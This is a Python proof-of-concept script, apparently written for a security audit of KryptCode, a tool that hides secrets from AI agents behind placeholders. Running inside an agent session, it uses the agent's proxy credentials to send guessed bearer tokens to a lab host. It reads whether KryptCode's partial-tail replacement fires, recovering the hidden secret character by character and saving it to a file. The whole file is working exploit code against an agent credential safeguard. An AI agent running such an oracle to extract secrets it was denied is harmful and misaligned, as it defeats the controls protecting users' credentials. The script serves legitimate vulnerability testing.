"""Run 4 finding check: recover a secret through KryptCode's partial-tail replacement (31b5a06).
Runs as an agent (inside `kryptcode exec`), so it only has the agent's proxy settings and placeholders.
It sends raw guesses (no placeholder) to an allowed host whose response ends with the guess
(api.lab.test /trunc/1 drops the last character of the echo), and reads whether KryptCode replaced
the tail by a placeholder. Usage: python3 -I oracle.py START_PREFIX TARGET_PLACEHOLDER OUTFILE
Writes the recovered value to OUTFILE (outside the evidence folder) and prints only lengths/counts."""
import base64, http.client, os, ssl, string, sys, time, urllib.parse

start, target, outf = sys.argv[1], sys.argv[2], sys.argv[3]
px = urllib.parse.urlsplit(os.environ["HTTPS_PROXY"])
auth = base64.b64encode(("%s:%s" % (urllib.parse.unquote(px.username), urllib.parse.unquote(px.password))).encode()).decode()
ctx = ssl.create_default_context(cafile=os.environ["SSL_CERT_FILE"])
conn = None
def ask(guess):
    global conn
    for _ in range(3):
        try:
            if conn is None:
                conn = http.client.HTTPSConnection(px.hostname, px.port, context=ctx, timeout=10)
                conn.set_tunnel("api.lab.test", 443, headers={"Proxy-Authorization": "Basic " + auth})
            conn.request("GET", "/trunc/1", headers={"Authorization": "Bearer " + guess + "Z"})
            return conn.getresponse().read().decode("latin-1")
        except (OSError, http.client.HTTPException):
            conn = None
    raise SystemExit("request failed")
CHARS = string.ascii_letters + string.digits + "-_"
prefix, n = start, 0
t0 = time.time()
while True:
    nxt = None
    for c in CHARS:
        n += 1
        body = ask(prefix + c)
        if body.endswith(target):
            nxt = c; break
    if nxt is None:
        break
    prefix += nxt
open(outf, "w").write(prefix)
print("recovered %d characters (start guess %d chars) with %d requests in %.1f s" % (len(prefix), len(start), n, time.time() - t0))
